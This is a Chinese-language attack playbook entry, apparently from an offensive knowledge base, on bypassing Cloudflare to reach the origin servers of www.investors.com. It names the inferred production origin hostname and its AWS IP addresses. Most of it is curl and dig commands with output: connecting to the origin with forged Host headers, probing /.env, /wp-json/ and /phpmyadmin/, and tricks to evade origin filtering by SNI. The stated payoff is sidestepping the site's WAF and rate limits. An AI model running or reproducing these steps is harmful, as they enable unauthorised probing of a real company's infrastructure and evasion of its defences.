# CF 源站绕过（investors.com 实例）：从非生产域名规律推生产源站 → 直连回源 200

## 0. 目标画像
- 业务域名：https://www.investors.com/（Dow Jones 系，CF 前置：server: cloudflare + cf-ray）
- 生产源站域名：investors-site.conibdprod.dowjones.io
  - 来源：由开发环境命名 `conibdnonprod` 的规律推测出生产 `conibdprod`，再 DNS 验证
  - A 记录：44.208.149.125 / 3.216.242.86 / 100.48.229.151（AWS，非 CF 段）
- 源站栈指纹：nginx/1.30.6 + x-powered-by: Next.js（content-length: 586414 首页）

## 1. 基线：证明前置 CF 生效
```bash
curl -sS -D - -o /dev/null https://www.investors.com/ | grep -iE 'server|cf-ray'
# server: cloudflare
# cf-ray: a57e...            <- 有 cf-ray
```

## 2. 源站解析
```bash
dig +short A investors-site.conibdprod.dowjones.io
# 44.208.149.125
# 3.216.242.86
# 100.48.229.151
```
CF 段判别：172.67.x / 104.16-31.x / 104.21.x / 188.114.x → CF；
44.208.x / 3.216.x（AWS us-east-1）→ 云上自有源站候选。

## 3. 直连源站 + 伪造 Host（回源验证）
```bash
# 443
curl -sk -D - --noproxy '*' \
  --resolve www.investors.com:443:44.208.149.125 \
  https://www.investors.com/ -o /dev/null
# HTTP/2 200
# server: nginx/1.30.6
# x-powered-by: Next.js
# content-length: 586414
# （无 cf-ray）

# 80
curl -s -D - --noproxy '*' \
  -H 'Host: www.investors.com' \
  http://44.208.149.125/ -o /dev/null
```

判据三连（缺一不算绕过成立）：
1. HTTP 200 且正文体量与线上首页同量级（本例 586414）；
2. 响应头 `server: nginx/...`，**没有 cf-ray**；
3. 同一 URL 走域名解析时为 `server: cloudflare` + 有 cf-ray。

## 4. 源站自身防护边界（为什么没白捡文件）
```bash
for p in /.env /wp-json/ /phpmyadmin/; do
  curl -sk -o /dev/null -w "$p %{http_code}/%{size_download}\n" \
    --noproxy '*' --resolve www.investors.com:443:44.208.149.125 \
    "https://www.investors.com$p"
done
# /.env        403/146      <- nginx 原生 403 页
# /wp-json/    401/76
# /phpmyadmin/ 404/231371   <- Next.js 渲染的 404
```
结论：源站有独立的 nginx 拒绝规则，敏感路径不因绕过 CF 而直出；
绕 CF 的实际收益是**整体旁路 WAF / 限速 / Cache 规则 + 拿到真实栈与直连暴露面**。

## 5. 选路注意
- 本机有 HTTP 代理时必须 `--noproxy '*'`，否则代理按 Host 分流会伪造出「回源成功」的假象（kb#28）。
- 证书 CN 与业务域名不一致 → `-k`。
- 直连 000/RST → 源站安全组只放 CF 回源段，或按 SNI 丢包：试清空 SNI（kb#305）
  或 CONNECT + 自定义 SNI 走 vhost（kb#345）。
- 直连 403 且带 cf-ray → 打到的还是 CF，IP 不是源站。

## 6. 方法论归属
源站子域如何定位、Host 头如何逐个 fuzz 命中真实业务系统：见 kb#94。
本条为该打法在「CF + AWS + Next.js 大厂站」上的落地实例与判据补充，
其中「非生产域名命名规律反推生产域名」是本案新增的入口技巧。